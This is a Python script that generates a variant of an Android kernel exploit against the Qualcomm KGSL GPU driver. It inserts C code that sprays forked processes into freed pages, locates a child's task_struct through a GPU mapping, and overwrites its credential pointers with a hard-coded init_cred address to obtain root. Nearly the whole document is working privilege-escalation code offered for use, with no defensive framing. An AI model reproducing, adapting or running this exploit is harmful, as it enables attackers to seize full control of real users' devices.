#!/usr/bin/env python3
# Generate the fork-slab KGSL variant:
#   trigger -> free orphan pages -> fork many children (their fresh task_structs
#   may land in the freed pages) -> read the orphan mapping via GPU -> locate a
#   child's task_struct by comm + pid -> prove liveness via /proc/<pid>/comm ->
#   write init_cred into real_cred/cred THROUGH THE GPU -> child reports root.
# No physical scanning, no VA->PA translation, no PTE forging for the escalation.
#
# Usage: python3 -I tools/gen_fork.py <kgsl-forge.c> <out.c>
import sys

s = open(sys.argv[1]).read()
marker = '    /* PTE spray */'

# Pre-wave: exhaust the task_struct cache BEFORE the orphan pages are freed,
# so the post-free forks must allocate fresh slabs from the buddy/PCP.
free_line = '    struct kgsl_gpuobj_free ff; memset(&ff,0,sizeof ff); ff.id=id;'
if free_line in s:
    pre = '''    /* pre-wave: burn existing task_struct cache objects before the free */
    { static pid_t pre[250]; int np = 0;
      for (int i = 0; i < 250; i++) {
          pid_t p = fork();
          if (p == 0) { for (;;) { struct timespec ts = {0, 500000000}; nanosleep(&ts, NULL); } _exit(0); }
          if (p < 0) break;
          pre[np++] = p;
      }
      printf("[F] pre-forked %d\\n", np); fflush(0);
    }
'''
    s = s.replace(free_line, pre + free_line, 1)
else:
    print("note: free marker not found; no pre-wave")

i = s.index(marker)   # recompute after the insertion shifted the text

tail = r'''    /* ===== fork-slab variant (deterministic escalation) ===== */
    enum { NCH = 400 };
    static pid_t kids[NCH];
    int nk = 0;
    for (int i = 0; i < NCH; i++) {
        pid_t p = fork();
        if (p == 0) {
            /* child: stay alive; shout when the cred write lands */
            for (;;) {
                if (getuid() == 0) {
                    int f = open("/data/local/tmp/root_proof",
                                 O_WRONLY|O_CREAT|O_TRUNC, 0644);
                    if (f >= 0) {
                        char b[64];
                        int n = snprintf(b, sizeof b, "ROOT pid=%d\n", getpid());
                        if (n > 0) { ssize_t z = write(f, b, n); (void)z; }
                        close(f);
                    }
                }
                struct timespec ts = {0, 200000000};
                nanosleep(&ts, NULL);
            }
            _exit(0);
        }
        if (p < 0) break;
        kids[nk++] = p;
    }
    printf("[F] forked %d children\n", nk); fflush(0);
    { struct timespec ts = {1, 0}; nanosleep(&ts, NULL); }

    static uint8_t fbuf[0x2000];
    uint32_t nzsum = 0;
    static const uint64_t INIT_CRED = 0xffffffc0014e6490ULL;
    int got = 0;
    for (int pi = 0; pi < 512 && !got; pi++) {
        tel_page(Gorph + (uint64_t)pi * 0x1000u, scg, 0x700u + (uint32_t)(pi & 0x7f));
        memcpy(fbuf, scratch, 0x1000);
        if (pi < 511) {
            tel_page(Gorph + (uint64_t)(pi+1) * 0x1000u, scg, 0x780u + (uint32_t)(pi & 0x7f));
            memcpy(fbuf + 0x1000, scratch, 0x1000);
        } else memset(fbuf + 0x1000, 0, 0x1000);

        /* reuse diagnostic: is the freed page actually populated? */
        {
            uint32_t nz = 0;
            for (uint32_t q = 0; q < 0x1000u; q += 8u)
                if (*(uint64_t *)(fbuf + q)) nz++;
            nzsum += nz;
            if ((pi & 63) == 63) {
                printf("[Fz] %d nzsum=%u\n", pi, nzsum); fflush(0);
                nzsum = 0;
            }
        }

        for (uint32_t c = 0; c + 8u < 0x2000u && !got; c++) {
            if (fbuf[c] != 'k') continue;
            if (!(fbuf[c+1]=='g'&&fbuf[c+2]=='s'&&fbuf[c+3]=='l'&&
                  fbuf[c+4]=='-'&&fbuf[c+5]=='a'&&fbuf[c+6]=='6'&&fbuf[c+7]=='4')) continue;

            uint32_t lo = (c > 0x2000u) ? c - 0x2000u : 0u;
            uint32_t hi = c + 0x2000u;
            if (hi > 0x2000u - 0xb00u) hi = 0x2000u - 0xb00u;

            for (uint32_t o = lo; o < hi && !got; o += 8u) {
                if (o < 0xa00u) continue;
                uint64_t v = *(uint64_t *)(fbuf + o);
                if (v < 0xffffffc000000000ULL || v >= 0xffffffc200000000ULL) continue;
                uint64_t v2 = *(uint64_t *)(fbuf + o + 0xb8u);
                if (v2 < 0xffffffc000000000ULL || v2 >= 0xffffffc200000000ULL) continue;
                uint32_t b = o - 0xa00u;
                if (c < b || c >= b + 0x1000u) continue;
                uint32_t tpid = *(uint32_t *)(fbuf + b + 0x3c8u);

                int known = (tpid == (uint32_t)getpid());
                for (int k = 0; k < nk && !known; k++)
                    if (tpid == (uint32_t)kids[k]) known = 1;
                if (!known) continue;

                /* linear offset of the object inside the orphan mapping */
                uint64_t base_off = (uint64_t)pi * 0x1000u + b;
                if (base_off + 0xac0u > 0x200000u) continue;
                if ((uint64_t)pi * 0x1000u + c >= 0x200000u) continue;

                printf("[F] cand pid=%u b=%x pi=%d cred=%016llx\n",
                       tpid, b, pi, (unsigned long long)v); fflush(0);

                /* liveness: overwrite 4 comm bytes through the GPU and read
                   /proc/<pid>/comm; only the live task follows the change */
                char cpath[64], cb[32];
                snprintf(cpath, sizeof cpath, "/proc/%u/comm", tpid);
                memset(cb, 0, sizeof cb);
                int cf = open(cpath, O_RDONLY);
                if (cf >= 0) { ssize_t z = read(cf, cb, 31); (void)z; close(cf); }
                printf("[F] comm before=[%s]\n", cb); fflush(0);

                uint64_t cpa = Gorph + (uint64_t)pi * 0x1000u + c;
                gw32(cpa, 0x7a7a7a7a, 0x700u); /* 'zzzz' */
                memset(cb, 0, sizeof cb);
                cf = open(cpath, O_RDONLY);
                if (cf >= 0) { ssize_t z = read(cf, cb, 31); (void)z; close(cf); }
                int live = (cb[0] == 'z' && cb[1] == 'z' && cb[2] == 'z' && cb[3] == 'z');
                printf("[F] comm after=[%s] live=%d\n", cb, live); fflush(0);
                if (!live) continue;

                /* write init_cred into real_cred and cred through the GPU */
                uint64_t pr = Gorph + (uint64_t)pi * 0x1000u + b + 0xa00u;
                uint64_t pc = pr + 0xb8u;
                gw32(pr,      (uint32_t)INIT_CRED, 0x710u);
                gw32(pr + 4u, (uint32_t)(INIT_CRED >> 32), 0x711u);
                gw32(pc,      (uint32_t)INIT_CRED, 0x712u);
                gw32(pc + 4u, (uint32_t)(INIT_CRED >> 32), 0x713u);

                for (int w = 0; w < 30 && !got; w++) {
                    struct timespec ts = {0, 100000000};
                    nanosleep(&ts, NULL);
                    int f = open("/data/local/tmp/root_proof", O_RDONLY);
                    if (f >= 0) { close(f); got = 1; }
                }
                printf("[F] proof %s\n", got ? "PRESENT" : "absent"); fflush(0);
            }
        }
        if ((pi & 31) == 31) { printf("[Fp] %d/512\n", pi); fflush(0); }
    }
    printf("[F] %s\n", got ? "ROOT achieved" : "no live slab hit this boot");
    fflush(0);
    park_forever("fork-slab done");
}
'''

s = s[:i] + tail
open(sys.argv[2], 'w').write(s)
print("fork variant generated")
